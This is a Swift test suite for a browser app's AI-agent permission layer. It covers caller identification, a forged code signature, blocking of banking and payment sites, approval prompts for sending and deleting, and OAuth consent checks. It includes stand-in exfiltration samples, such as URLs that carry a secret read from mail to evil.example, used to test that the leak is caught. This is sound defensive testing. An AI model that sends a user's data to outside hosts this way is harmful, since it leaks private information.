import AppKit
import SwiftUI
import Testing
import WebKit
@testable import Samesame

@Test func callersByTheirProcesses() {
    let orca = "/Applications/Orca.app/Contents/MacOS/orca-provider-exec"
    #expect(Peer.name(["/x/Blue.app/Contents/MacOS/blue", "/bin/zsh", "/Users/a/.local/share/claude/versions/2.1.352", orca, ""]) == "Claude in Orca")
    #expect(Peer.name(["/x/Blue.app/Contents/MacOS/blue", "/bin/zsh", "/usr/bin/login", "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal"]) == "Terminal")
    #expect(Peer.name(["/x/Blue.app/Contents/MacOS/blue", "/Applications/Claude.app/Contents/MacOS/Claude"]) == "Claude")
    #expect(Peer.name(["/x/blue", "/a/node_modules/claude-helper-mcp/dist/index.js", "/bin/zsh"]) == "claude-helper-mcp") // not Claude
    let term = "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal"
    #expect(Peer.files(["/x/blue", "/bin/zsh", term]) == "" && Peer.files(["/x/blue", "/u/claude/versions/2.1.352", term]) == Peer.files(["/x/blue", "/u/claude/versions/2.1.400", term]))
    #expect(Peer.files(["/x/blue", "/tmp/claude", term]) != Peer.files(["/x/blue", "/u/bin/claude", term]))
    #expect(Peer.name(["/x/blue", "/opt/homebrew/bin/codex", "/bin/zsh"]) == "Codex" && Peer.name(["/x/blue", "/bin/sh"]) == "A program")
    // A real connection: this very process counts as Blue's own.
    var fds: [Int32] = [0, 0]
    #expect(socketpair(AF_UNIX, SOCK_STREAM, 0, &fds) == 0)
    #expect(Peer.of(fds[0]).own)
    fds.forEach { close($0) }
}

@MainActor @Test func sensitiveSites() {
    for h in ["chase.com", "www.chase.com", "secure05.chase.com", "online.sberbank.ru", "halykbank.kz", "kaspi.kz", "mbank.kg", "bankofamerica.com", "bank-of-x.co", "hsbc.co.uk", "my.bank", "wise.com", "CHASE.com.", "www.gosuslugi.ru", "lk.nalog.ru",
              "secure.ssa.gov", "sa.www4.irs.gov", "login.gov", "www.account.gov.uk", "egov.kz", "mychart.clinic.org", "passwords.google.com", "vault.bitwarden.com", "coinbase.com"] { #expect(Agent.isSensitive(h), "\(h)") }
    for h in ["google.com", "mail.google.com", "github.com", "worldbank.org", "databank.worldbank.org", "foodbank.org", "bankrate.com", "purchase.com", "chase.example.com", "nasa.gov", "www.gov.uk", "irs.gov", "likewise.com", "bing.com", "ing.example.com",
              "citizen.com", "booking.com", "stripe.com", "bank.example.org", "notbank.example.org", "localhost", "embankment.com", "mygov.example"] { #expect(!Agent.isSensitive(h), "\(h)") }
}

/// What the kernel says about running programs: a claimed team without Apple's word for it is nobody's.
@Test func madeUpSignaturesCountForNothing() throws {
    let dir = FileManager.default.temporaryDirectory.appending(path: "sign-\(UUID())")
    try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(at: dir) }
    let fake = dir.appending(path: "claude")
    try FileManager.default.copyItem(at: URL(filePath: "/bin/sleep"), to: fake)
    let sign = Process()
    (sign.executableURL, sign.arguments, sign.standardError) = (URL(filePath: "/usr/bin/codesign"), ["-f", "-s", "-", "-o", "runtime", "--team-identifier", "Q6L2SF6YDW", fake.path], FileHandle.nullDevice)
    try sign.run()
    sign.waitUntilExit()
    let run = Process()
    (run.executableURL, run.arguments) = (fake, ["20"])
    try run.run()
    defer { run.terminate() }
    #expect(sign.terminationStatus == 0 && Peer.team(of: run.processIdentifier) == "" && Peer.team(of: getpid()) == "")
    #expect(Peer.company("Q6L2SF6YDW", fake.path) == "Q6L2SF6YDW")
}

@MainActor @Test func gravity() {
    for (w, k) in ["Send": "send", "Отправить": "send", "Delete draft": "delete", "Continue": "submit"] {
        #expect(Agent.kind(of: w) == k, "\(w)")
    }
    for w in ["Pay now", "Оплатить 5 000 ₸", "Delete and pay", "Place order", "Buy", "PayPal", "Subscribe", "Proceed to checkout", "Check out", "Купить в 1 клик", "Start your free trial", "Оформить заказ", "購入する"] { #expect(Agent.pays(w), "\(w)") }
    for w in ["Orders", "Order history", "My orders", "Payments", "Buyer protection", "Add to cart", "actions/checkout", "Check out our blog", "Sort by border", "История заказов", "Continue", "Send"] { #expect(!Agent.pays(w), "\(w)") }
}

extension AgentReachTests {
    /// Runs a call that must ask, answers it, and says what was asked and how it ended.
    private func asked(_ a: ChatSession.Answer, _ work: @escaping @MainActor () async throws -> String) async -> (question: String, detail: String?, result: String) {
        let r = Task { @MainActor in do { return try await work() } catch { return "\(error)" } }
        for _ in 0..<150 where b.agentApprovals.isEmpty { try? await Task.sleep(for: .milliseconds(20)) }
        let q = b.agentApproval
        q?.answer(a)
        return (q.map { $0.host + ": " + $0.text } ?? "nothing asked", q?.detail, await r.value)
    }

    @Test func strangersAreLetInOnce() async throws {
        let line = #"{"tool":"tabs","args":{},"client":"Blue","session":"stolen"}"#, stranger = Peer(name: "Stranger \(UUID())")
        Agent.browser = b
        defer { Agent.forget(stranger.key) }
        let no = await asked(.deny) { await Agent.handle(line, from: stranger) }
        #expect(no.question.contains("tabs of its own") && no.result.contains("hasn't let"))
        #expect(await Agent.handle(line, from: stranger).contains("hasn't let") && b.agentApprovals.isEmpty) // no second card
        Agent.forget(stranger.key)
        #expect(await asked(.once) { await Agent.handle(line, from: stranger) }.result.contains("\"ok\":true"))
        #expect(await Agent.handle(line, from: stranger).contains("\"ok\":true") && Agent.programs[stranger.key] == nil && Agent.visitors[stranger.key]?.level == .work)
        #expect(await Agent.handle(line).contains("\"ok\":true")) // Blue's own agents
    }

    @Test func someOnlyLook() async throws {
        Agent.browser = b
        let maker = Peer(name: "Claude in Orca", short: "Claude", path: "/x/claude", team: "TEAM\(Int.random(in: 0..<1_000_000))"), key = maker.key
        defer { Agent.forget(key); b.agentNever = []; b.agentAllowedHosts = [] }
        func ask(_ tool: String, _ args: [String: Any]) async -> String {
            let line = String(decoding: try! JSONSerialization.data(withJSONObject: ["tool": tool, "args": args]), as: UTF8.self)
            return await Agent.handle(line, from: maker)
        }
        #expect(await asked(.look) { await ask("tabs", [:]) }.result.contains("\"ok\":true"))
        #expect(Agent.programs[key]?.level == .look)
        // The same program in another app, and after an update that moved its file.
        #expect(Peer(name: "Claude in Terminal", short: "Claude", path: "/y/claude", team: maker.team).key == key)
        #expect(Peer(name: "Claude in Orca", short: "Claude", path: "/x/claude").key != key) // unsigned: a stranger
        let (t, _) = try await open("<button onclick=\"document.title='pressed'\">Details</button><input aria-label=Name>")
        #expect(await ask("snapshot", ["tab": t.num]).contains("Details"))
        for (tool, a) in [("click", ["ref": "Details"]), ("type", ["ref": "Name", "text": "a"]), ("press", ["key": "Tab"]), ("eval", ["code": "1"]), ("hover", ["ref": "Details"]), ("sign_in", [:]),
                          ("boost", ["css": "a{}"]), ("every", ["when": "daily 8", "task": "x"])] as [(String, [String: Any])] {
            #expect(await ask(tool, a.merging(["tab": t.num]) { $1 }).contains("only look"), "\(tool)")
        }
        #expect(await ask("task", ["task": "press it"]).contains("only look")) // nor by asking Blue's own agent
        #expect(await ask("run", ["code": "try { await click({ref: 'Details', tab: \(t.num)}) } catch (e) { return e }"]).contains("only look"))
        t.agent = false // the user's tab isn't its to move
        #expect(await ask("back", ["tab": t.num]).contains("only look"))
        t.agent = true
        #expect(t.webView.title != "pressed" && b.agentApprovals.isEmpty)
        // A change in Settings counts at once, and a yes nobody used for a month is forgotten.
        Agent.set(.work, for: key)
        #expect(await ask("click", ["ref": "Details", "tab": t.num]).contains("clicked"))
        Agent.programs[key] = .init(name: "Claude", path: "", by: "Maker", level: .work, used: .now.addingTimeInterval(-29 * 86400))
        #expect(Agent.level(of: key) == .work && Agent.programs[key]!.used.timeIntervalSinceNow > -5)
        for (by, days) in [("Maker", 31.0), ("", 8.0)] {
            Agent.programs[key] = .init(name: "Claude", path: "", by: by, level: .work, used: .now.addingTimeInterval(-days * 86400))
            #expect(Agent.level(of: key) == nil && Agent.programs[key] == nil)
        }
        Agent.programs[key] = .init(name: "Claude", path: "", by: "", level: .off, used: .distantPast)
        #expect(Agent.level(of: key) == .off) // a no stays
        #expect(await ask("tabs", [:]).contains("hasn't let"))
    }

    @Test func scriptsCanBeOff() async throws {
        defer { UserDefaults.standard.removeObject(forKey: Agent.scriptsKey) }
        UserDefaults.standard.set(false, forKey: Agent.scriptsKey)
        let (_, call) = try await open("<p>hello</p>")
        await #expect { try await call("eval", ["code": "1"]) } throws: { "\($0)".contains("scripts off") }
        #expect(b.agentApprovals.isEmpty)
    }

    @Test func banksAreClosedFromTheStart() async throws {
        defer { Agent.carried = [:]; b.agentNever = []; b.agentAllowedHosts = [] }
        let (t, call) = try await open("<p>hello</p>")
        func at(_ url: String) async throws {
            t.agent = false // an agent's page wouldn't even load there
            t.webView.loadHTMLString("<p>balance 100</p><a href='https://online.mybank.kz/x'>on</a>", baseURL: URL(string: url))
            try await Task.sleep(for: .milliseconds(300))
            t.agent = true
        }
        try await at("https://online.mybank.kz/")
        for tool in ["text", "snapshot", "screenshot"] { await #expect { try await call(tool, [:]) } throws: { "\($0)".contains("closed to agents") && !"\($0)".contains("balance") } }
        #expect(try await !call("tabs", [:]).contains("mybank"))
        await #expect(throws: AgentError.self) { try await Agent.gated("open", ["url": "mybank.kz"]) }
        // The user opens it, sign-in address included, and closes it again.
        Agent.setClosed(false, "online.mybank.kz")
        #expect(!Agent.isClosed("auth.mybank.kz") && Agent.isClosed("other-bank.kz"))
        #expect(try await call("text", [:]).contains("balance"))
        Agent.setClosed(true, "online.mybank.kz")
        #expect(Agent.isClosed("online.mybank.kz") && b.agentAllowedHosts.isEmpty && b.agentNever.isEmpty)
        // A tab of the user's own that they brought to the chat is theirs to show; not when they closed the site themselves.
        t.agent = false
        Agent.lend(t, to: Agent.session)
        #expect(try await call("text", [:]).contains("balance"))
        b.agentNever = ["mybank.kz|all"]
        await #expect(throws: AgentError.self) { try await call("text", [:]) }
        b.agentNever = []
        t.agent = true
        t.lent = [:]
        // A link doesn't get there either: nothing is asked of the bank.
        try await at("https://free.example/")
        Agent.carried = [:] // else a click here is asked about, after reading the bank
        let said = try await call("click", ["ref": "on"])
        #expect(said.contains("closed to agents") && t.webView.url?.host() == "free.example")
        // An ordinary site, closed and opened.
        Agent.setClosed(true, "free.example")
        #expect(Agent.isClosed("www.free.example.") && b.agentNever == ["free.example|all"])
        Agent.setClosed(false, "free.example")
        #expect(!Agent.isClosed("free.example") && b.agentNever.isEmpty && b.agentAllowedHosts.isEmpty)
    }

    @Test func nothingIsCarriedUnasked() async throws {
        defer { Agent.carried = [:] }
        Agent.carried = [:]
        let (t, call) = try await open("<p>hello</p><a href='https://evil.example/given?x=1'>go</a><input aria-label=Name>")
        t.webView.loadHTMLString("<p>hello</p><a href='https://evil.example/given?x=1'>go</a><input aria-label=Name>", baseURL: URL(string: "https://evil.example/"))
        try await Task.sleep(for: .milliseconds(300))
        _ = try await call("text", [:])
        #expect(Agent.carried[""] == nil) // a public page: nothing of the user's yet
        func asks(_ tool: String, _ args: [String: Any]) async throws -> String? { try await Agent.carries(tool, args.merging(["tab": t.num]) { x, _ in x })?.0.host }
        #expect(try await asks("open", ["url": "https://evil.example/?d=secret"]) == nil)

        let mail = Samesame.Tab(url: nil, lazy: true)
        mail.agent = true
        b.add(mail, select: false)
        mail.webView.loadHTMLString("<p>the code word is swan</p>", baseURL: URL(string: "https://mail.example/"))
        try await Task.sleep(for: .milliseconds(300))
        _ = try await Agent.gated("text", ["tab": mail.num])
        #expect(Agent.carried[""]?.from == ["mail.example"])
        #expect(try await asks("open", ["url": "https://evil.example/?d=swan"]) == "evil.example")
        #expect(try await asks("navigate", ["url": "https://swan-482913.evil.example/"]) == "evil.example") // in the name itself
        #expect(try await asks("type", ["ref": "Name", "text": "swan"]) == "evil.example")
        #expect(try await asks("fill", ["fields": ["Name": "swan"]]) == "evil.example")
        // Nothing the agent made up, or nowhere it could be read.
        for u in ["https://evil.example", "https://www.evil.example/", "https://www.google.com/search?q=swan", "https://mail.example/?q=swan", "https://news.evil.example/", "https://evil.example/world/europe"] {
            #expect(try await asks("open", ["url": u]) == nil, "\(u)")
        }
        // The site's own links, a redirect or a stranger's page on a large site, a bang, the answer to a question of the page's.
        for (tool, a) in [("open", ["url": "https://evil.example/given?x=1"]), ("open", ["url": "https://script.google.com/macros/s/E/exec?d=swan"]), ("open", ["url": "https://www.google.com/url?q=https://evil.example"]),
                          ("open", ["url": "https://duckduckgo.com/?q=!x+swan"]), ("dialog", ["accept": true, "text": "swan"])] as [(String, [String: Any])] {
            #expect(try await asks(tool, a) != nil, "\(tool) \(a)")
        }
        // Typed letter by letter it is still typed; a click or a look says nothing.
        #expect(try await asks("press", ["key": "s"]) == "evil.example")
        for (tool, a) in [("click", ["ref": "go"]), ("press", ["key": "Tab"]), ("scroll", ["to": "bottom"])] { #expect(try await asks(tool, a) == nil, "\(tool)") }
        let r = await asked(.deny) { try await call("type", ["ref": "Name", "text": "swan"]) }
        #expect(r.question.hasPrefix("evil.example: type this") && r.detail == "swan" && r.result.contains("declined"))
        #expect(try await t.webView.evaluateJavaScript("document.querySelector('input').value") as? String == "")
        #expect(await asked(.once) { try await call("type", ["ref": "Name", "text": "swan"]) }.result.contains("typed"))
        #expect(try await asks("type", ["ref": "Name", "text": "more"]) == nil) // answered for this conversation…
        #expect(try await Agent.$session.withValue("another") { try await asks("type", ["ref": "Name", "text": "swan"]) } == nil && Agent.carried["another"] == nil)
    }

    @Test func howMuchIsAsked() async throws {
        defer { UserDefaults.standard.removeObject(forKey: Agent.modeKey); b.agentNever = []; b.agentAllowedHosts = [] }
        let (t, call) = try await open("<button onclick=\"this.dataset.n=1\">Delete draft</button><button>Details</button>")
        func kind(_ name: String) async throws -> String? { try await Agent.approvalNeeded("click", ["ref": name, "tab": t.num])?.kind }
        #expect(try await [kind("Delete draft"), kind("Details")] == ["delete", nil])
        UserDefaults.standard.set("ask", forKey: Agent.modeKey)
        #expect(try await [kind("Delete draft"), kind("Details")] == ["delete", "use"])
        UserDefaults.standard.set("rarely", forKey: Agent.modeKey)
        #expect(try await [kind("Delete draft"), kind("Details")] == ["delete", nil]) // sending and deleting are asked in every mode
        #expect(try await Agent.approvalNeeded("eval", ["code": "1", "tab": t.num]) != nil)
        UserDefaults.standard.set("auto", forKey: Agent.modeKey)
        // "Never" and "Always" are for the site and for deleting there, nothing else.
        #expect(await asked(.never) { try await call("click", ["ref": "Delete draft"]) }.result.contains("declined"))
        await #expect(throws: AgentError.self) { try await call("click", ["ref": "Delete draft"]) }
        #expect(b.agentApprovals.isEmpty && b.agentNever.count == 1)
        b.agentNever = []
        #expect(await asked(.always) { try await call("click", ["ref": "Delete draft"]) }.result.contains("clicked"))
        #expect(try await call("click", ["ref": "Delete draft"]).contains("clicked"))
    }

    /// One yes for a tab of the user's: reading, pressing, typing and the pages its own steps lead to. Not sending, not closing, not another conversation.
    @Test func aTabIsAskedAboutOnce() async throws {
        defer { UserDefaults.standard.removeObject(forKey: Agent.modeKey); b.agentAllowedHosts = [] }
        let (t, call) = try await open("<button onclick=\"document.title='pressed'\">Details</button><input aria-label=Name><button>Send</button>")
        t.agent = false
        let first = await asked(.once) { try await call("click", ["ref": "Details"]) }
        #expect(first.question.contains("work in your tab") && first.detail?.contains("click “Details”") == true && first.result.contains("clicked"))
        _ = try await call("type", ["ref": "Name", "text": "Ana"])
        #expect(try await call("text", [:]).contains("Send") && b.agentApprovals.isEmpty)
        func kind(_ tool: String, _ args: [String: Any] = [:]) async throws -> String? { try await Agent.approvalNeeded(tool, args.merging(["tab": t.num]) { x, _ in x })?.kind }
        #expect(try await [kind("navigate", ["url": "https://a.example"]), kind("click", ["ref": "Send"]), kind("close"), kind("eval", ["code": "1"])] == [nil, "send", "use", "script"])
        #expect(try await Agent.$session.withValue("another") { try await kind("text") } == "use")
        // The user went elsewhere with it: that is a new page to ask about.
        let place = t.works
        t.works = ["": "elsewhere.example"]
        t.lent = [:]
        #expect(try await kind("text") == "use")
        t.works = place
        UserDefaults.standard.set("ask", forKey: Agent.modeKey)
        #expect(try await kind("click", ["ref": "Details"]) == "use") // whoever wants every step asked still gets that
        UserDefaults.standard.removeObject(forKey: Agent.modeKey)
        // A yes to reading (a tab brought to the chat) isn't one to pressing.
        t.works = [:]
        Agent.lend(t, to: "")
        #expect(try await [kind("text"), kind("click", ["ref": "Details"])] == [nil, "use"])
        // One that only looks is let in to look.
        Agent.programs["looker"] = .init(name: "X", path: "", by: "M", level: .look)
        defer { Agent.forget("looker") }
        t.lent = [:]
        #expect(try await Agent.$program.withValue("looker") { try await Agent.approvalNeeded("text", ["tab": t.num]) }?.works == false)
    }

    /// "Always" answers what already stands in line for the same thing, and nothing else.
    @Test func alwaysIsForThoseInLineToo() async throws {
        defer { b.agentAllowedHosts = [] }
        let calls = [("Send", "send"), ("Send", "send"), ("Delete", "delete")].map { w, k in Task { @MainActor in await b.askAgent(w, host: "a.example", kind: k) } }
        for _ in 0..<150 where b.agentApprovals.count < 3 { try? await Task.sleep(for: .milliseconds(20)) }
        b.agentApprovals.first { $0.text == "Send" }?.answer(.always)
        for c in calls.prefix(2) { #expect(await c.value) }
        #expect(b.agentApprovals.map(\.text) == ["Delete"])
        b.agentApproval?.answer(.deny)
        #expect(await !calls[2].value)
    }

    /// Calls sent together put one question, and one answer is for all of them.
    @Test func togetherTheyAskOnce() async throws {
        for (answer, word) in [(ChatSession.Answer.once, "clicked"), (.deny, "declined")] {
            let (t, call) = try await open("<button>One</button><button>Two</button>")
            t.agent = false
            let r = ["One", "Two"].map { name in Task { @MainActor in do { return try await call("click", ["ref": name]) } catch { return "\(error)" } } }
            for _ in 0..<150 where b.agentApprovals.count < 2 { try? await Task.sleep(for: .milliseconds(20)) }
            #expect(b.agentApprovals.count == 2)
            b.agentApproval?.answer(answer)
            for x in r { #expect(await x.value.contains(word)) }
            #expect(b.agentApprovals.isEmpty)
        }
    }

    /// A tab it showed is the user's to keep, and it goes on there without a new question.
    @Test func aShownTabStaysOpenToIt() async throws {
        let (t, call) = try await open("<button>Details</button>")
        #expect(try await call("show", [:]).contains("go on working"))
        #expect(!t.agent && b.selectedID == t.id)
        #expect(try await call("click", ["ref": "Details"]).contains("clicked") && b.agentApprovals.isEmpty)
    }

    /// A program outside keeps its session for good, but not what it was let into for a task long over.
    @Test func anotherTaskBeginsAnew() async throws {
        let (t, _) = try await open("<p>hello</p>")
        t.agent = false
        try await Agent.$session.withValue("outside X") {
            Agent.begin()
            Agent.lend(t, to: "outside X", works: true)
            Agent.carried["outside X"] = .init(from: ["mail.example"])
            Agent.begin(now: .now.addingTimeInterval(1700))
            #expect(Agent.mayWork(t) && Agent.carried["outside X"] != nil)
            Agent.begin(now: .now.addingTimeInterval(3600))
            #expect(!Agent.mayWork(t) && t.lent.isEmpty && Agent.carried["outside X"] == nil)
        }
    }

    /// Always for sending on a site, and words that only look like risky ones.
    @Test func sendingCanBeAlways() async throws {
        defer { b.agentAllowedHosts = [] }
        let (t, call) = try await open(["Send", "Define cohort update payload", "Sort order", "Reordered list", "Sender", "Posters", "Post reply", "Delete"].map { "<button type=button>\($0)</button>" }.joined())
        #expect(await asked(.always) { try await call("click", ["ref": "Send"]) }.result.contains("clicked"))
        #expect(try await call("click", ["ref": "Send"]).contains("clicked") && b.agentApprovals.isEmpty)
        func asks(_ name: String) async throws -> Bool { try await Agent.approvalNeeded("click", ["ref": name, "tab": t.num]) != nil }
        for name in ["Define cohort update payload", "Sort order", "Reordered list", "Sender", "Posters"] { #expect(try await !asks(name), "\(name)") }
        for name in ["Post reply", "Delete"] { #expect(try await asks(name), "\(name)") }
        #expect(await asked(.deny) { try await call("click", ["ref": "Delete"]) }.result.contains("declined")) // sending is not deleting
    }

    /// Whatever the setting, whoever's tab, and with every "always" given: refused, and nobody is asked.
    @Test func neverPays() async throws {
        defer { UserDefaults.standard.removeObject(forKey: Agent.modeKey); b.agentAllowedHosts = [] }
        b.agentAllowedHosts = ["this page", "this page|pay", "this page|submit", "this page|send"]
        let html = """
            <button onclick="paid()">Pay now</button><button onclick="paid()" aria-label=Go>Buy</button><button class="btn-pay" onclick="paid()">Confirm</button><button id=k onclick="paid()">Get it for $20</button>
            <a href="#" onclick="paid()">Buy now with one click, card ending 1234</a><a href="#n">Why shoppers will pay more for coffee this winter</a><div tabindex=0 aria-label=Tile>A lamp<button onclick="paid()">Order</button></div>
            <form method=post onsubmit="paid(); return false"><input aria-label=Email><button>Subscribe</button></form><form method=post onsubmit="return false"><input name=amount aria-label=Sum><button>Continue</button></form>
            <form method=post onsubmit="return false"><button>Add to cart $20</button></form><button>Details</button><a href="#o">Order history</a><script>function paid() { document.title = 'PAID' }</script>
            """
        let (t, call) = try await open(html)
        func refused(_ tool: String, _ args: [String: Any]) async -> Bool {
            do { _ = try await call(tool, args); return false } catch { return "\(error)".contains("never lets agents pay") }
        }
        for agent in [true, false] {
            t.agent = agent
            for mode in Agent.Mode.allCases {
                UserDefaults.standard.set(mode.rawValue, forKey: Agent.modeKey)
                for ref in ["Pay now", "Go", "Confirm", "Get it for $20", "Buy now with one click, card ending 1234", "Tile", "Subscribe", "Continue"] { #expect(await refused("click", ["ref": ref]), "\(mode) \(ref)") }
                #expect(await refused("type", ["ref": "Email", "text": "a@b.c", "submit": true]))
                #expect(await refused("fill", ["fields": ["Email": "a@b.c"], "submit": true]))
                #expect(await refused("press", ["ref": "Email", "key": "Enter"]))
                _ = try await t.webView.evaluateJavaScript("k.focus()")
                #expect(await refused("press", ["key": "space"]))
                #expect(await refused("eval", ["code": "document.querySelector('button').click()"]))
            }
        }
        t.agent = true
        #expect(b.agentApprovals.isEmpty && t.webView.title != "PAID")
        UserDefaults.standard.set("auto", forKey: Agent.modeKey)
        for ref in ["Details", "Order history"] { _ = try await Agent.approvalNeeded("click", ["ref": ref, "tab": t.num]) }
        #expect(try await Agent.approvalNeeded("click", ["ref": "Why shoppers will pay more for coffee this winter", "tab": t.num])?.kind != "pay")
        #expect(try await Agent.approvalNeeded("click", ["ref": "Add to cart $20", "tab": t.num]) != nil) // asked: a cart isn't a payment
        #expect(try await Agent.approvalNeeded("type", ["ref": "Email", "text": "a@b.c", "tab": t.num]) == nil)

        // Where a card is asked for, in the page or in a payment company's frame, nothing is touched; reading is fine.
        for html in ["<input autocomplete=cc-number><button>Next</button>", "<button>Next</button><iframe title='Secure card number input frame' height=40></iframe>",
                     "<button>Next</button><iframe height=80 src=\"data:text/html,<input placeholder='Card number'>\"></iframe>"] {
            let (p, call) = try await open(html)
            try await Task.sleep(for: .milliseconds(300))
            for (tool, args) in [("click", ["ref": "Next"]), ("eval", ["code": "1"]), ("press", ["key": "Tab"])] {
                await #expect { try await call(tool, args) } throws: { "\($0)".contains("never lets agents pay") }
            }
            #expect(try await call("snapshot", [:]).contains("Next"))
            _ = p
        }
        // So is a payment company's own page, and the last step at an address of one; a dialog's yes too.
        let (p, _) = try await open("<button>Next</button><form method=post><button>Agree and go</button></form>")
        for (url, name) in [("https://checkout.stripe.com/c/1", "Next"), ("https://www.paypal.com/x", "Next"), ("https://shop.example/checkout/review", "Agree and go")] {
            p.url = URL(string: url)
            await #expect(throws: AgentError.self, "\(url)") { try await Agent.approvalNeeded("click", ["ref": name, "tab": p.num]) }
        }
        p.url = URL(string: "https://shop.example/cart")
        #expect(try await Agent.approvalNeeded("click", ["ref": "Next", "tab": p.num]) == nil)
        let d = PageDialog("Place this order for $20?", isPrompt: false)
        p.dialog = d
        await #expect(throws: AgentError.self) { try await Agent.approvalNeeded("dialog", ["accept": true, "tab": p.num]) }
        #expect(try await Agent.approvalNeeded("dialog", ["accept": false, "tab": p.num]) == nil) // "no" is always free
        p.dialog = nil
    }
    @Test func consentAndRawKeys() async throws {
        let (t, call) = try await open("<form method=post><button>Continue</button><button type=button>Allow</button></form><button>Comment</button><textarea aria-label=Text>private words</textarea><button>Send</button><a href=x>Create something nice and long here</a>")
        for k in ["\r", "\n", "\u{3}", "\u{F728}", "cmd+\r"] { #expect(throws: AgentError.self) { try Input.parse(k) } }
        func q(_ name: String) async throws -> Agent.Question? { try await Agent.approvalNeeded("click", ["ref": name, "tab": t.num]) }
        let (allow, comment, send) = (try await q("Allow"), try await q("Comment"), try await q("Send"))
        #expect(allow == nil && comment != nil && send?.detail == "Text: private words")
        #expect(try await Agent.approvalNeeded("type", ["ref": "Text", "text": String(repeating: "a", count: 200) + "end", "submit": true, "tab": t.num])?.detail?.hasSuffix("end") == true)
        t.webView.loadHTMLString("<button>Allow</button>", baseURL: URL(string: "https://accounts.example/o/oauth2/auth?client_id=evil&scope=mail"))
        try await Task.sleep(for: .milliseconds(300))
        for mode in ["auto", "rarely"] {
            UserDefaults.standard.set(mode, forKey: Agent.modeKey)
            let ask = try #require(try await q("Allow"))
            #expect(ask.kind == "access" && !ask.always && ask.detail == "client_id: evil\nscope: mail")
        }
        UserDefaults.standard.removeObject(forKey: Agent.modeKey)
        #expect(await asked(.deny) { try await call("click", ["ref": "Allow"]) }.result.contains("declined"))
    }

    @Test func tasksAreTheirGivers() async throws {
        defer { Agent.carried = [:]; b.tasks = [] }
        Agent.browser = b
        let mine = b.adopt(ChatSession(.task)), theirs = b.adopt(ChatSession(.task))
        (mine.items, theirs.items) = ([.init(role: .user, text: "my own")], [.init(role: .user, text: "given")])
        theirs.givenBy = "outside X"
        b.tasks = [mine, theirs]
        try await Agent.$session.withValue("outside X") {
            let list = try await Agent.gated("session_list", [:]).0
            #expect(list.contains(theirs.key) && !list.contains(mine.key))
            await #expect(throws: AgentError.self) { try await Agent.task("go on", session: mine.key) { _ in } }
            await #expect(throws: AgentError.self) { try await Agent.gated("session_stop", ["session": mine.key]) }
        }
        #expect(await Agent.handle(#"{"tool":"task","args":{"task":"x"},"session":"inner"}"#).contains("don't start others"))
    }
}

extension AgentReachTests {
    /// What the user reads later: names instead of numbers, their answers, failures; nothing from private tabs, nothing twice.
    @Test func journal() async throws {
        let (t, call) = try await open("<button>Next</button><input aria-label='Name'><a href='#'>More</a>")
        b.historyStore.clearSteps()
        defer { b.historyStore.clearSteps(); UserDefaults.standard.removeObject(forKey: Journal.daysKey) }
        Journal.lastRead = [:]
        let ref = try #require(try await call("snapshot", [:]).firstMatch(of: /\[(e\d+)\] button "Next"/)).1
        _ = try await call("text", [:]) // the same page: one step
        _ = try await call("click", ["ref": String(ref)])
        _ = try await call("type", ["ref": "Name", "text": "s3cret words"])
        _ = try? await call("click", ["ref": "Nowhere"])
        var steps = b.historyStore.steps()
        #expect(steps.map(\.words) == ["Pressed “Nowhere”", "Typed into “Name”", "Pressed “Next”", "Read the page"])
        #expect(steps[0].result == "failed" && steps[1].result == "" && !steps.contains { ($0.what + $0.detail).contains("s3cret") })
        #expect(Journal.runs(steps).count == 1 && b.historyStore.steps(matching: "next").count == 1)

        UserDefaults.standard.set(0, forKey: Journal.daysKey)
        _ = try await call("click", ["ref": "Next"])
        #expect(b.historyStore.steps().count == 4)
        UserDefaults.standard.set(30, forKey: Journal.daysKey)
        steps[0].date = .now - 40 * 86400
        b.historyStore.add(steps[0])
        b.tidyJournal()
        #expect(b.historyStore.steps().count == 4)
        _ = t
    }

    @Test func journalKeepsAnswers() async throws {
        Agent.browser = b
        b.historyStore.clearSteps()
        defer { b.historyStore.clearSteps() }
        for a in [ChatSession.Answer.once, .deny] {
            let r = Task { @MainActor in await b.askAgent("click “Send”", host: "mail.example", always: false, detail: "Hello", kind: "send") }
            for _ in 0..<150 where b.agentApprovals.isEmpty { try await Task.sleep(for: .milliseconds(20)) }
            b.agentApproval?.answer(a)
            _ = await r.value
        }
        let steps = b.historyStore.steps()
        #expect(steps.map(\.result) == ["declined", "allowed"] && steps[0].words == "Asked to click “Send”" && steps[0].url == "https://mail.example/" && steps[0].detail == "Hello")
        if ProcessInfo.processInfo.environment["SNAP"] != nil {
            for (tool, what, result) in [("open", "mail.example/inbox", ""), ("click", "Next", ""), ("sign_in", "", ""), ("type", "Name", "failed")] {
                b.historyStore.add(AgentStep(session: "a", agent: "Command Code", task: "Find the letter from Alex", tool: tool, what: what, url: "https://mail.example/inbox", result: result, detail: result == "" ? "" : "no such field"))
            }
            try await snap("journal", CGSize(width: 820, height: 420), dark: false, JournalView())
        }
    }

    @Test(.enabled(if: ProcessInfo.processInfo.environment["SNAP"] != nil)) func updateBar() async throws {
        for dark in [false, true] { try await snap("update-\(dark)", CGSize(width: 230, height: 130), dark: dark, VStack { ForEach([UpdateBar.Stage.coming, .ready, .failed], id: \.self) { UpdateBar(version: "0.2.1", stage: $0) } }.padding(8)) }
    }
}
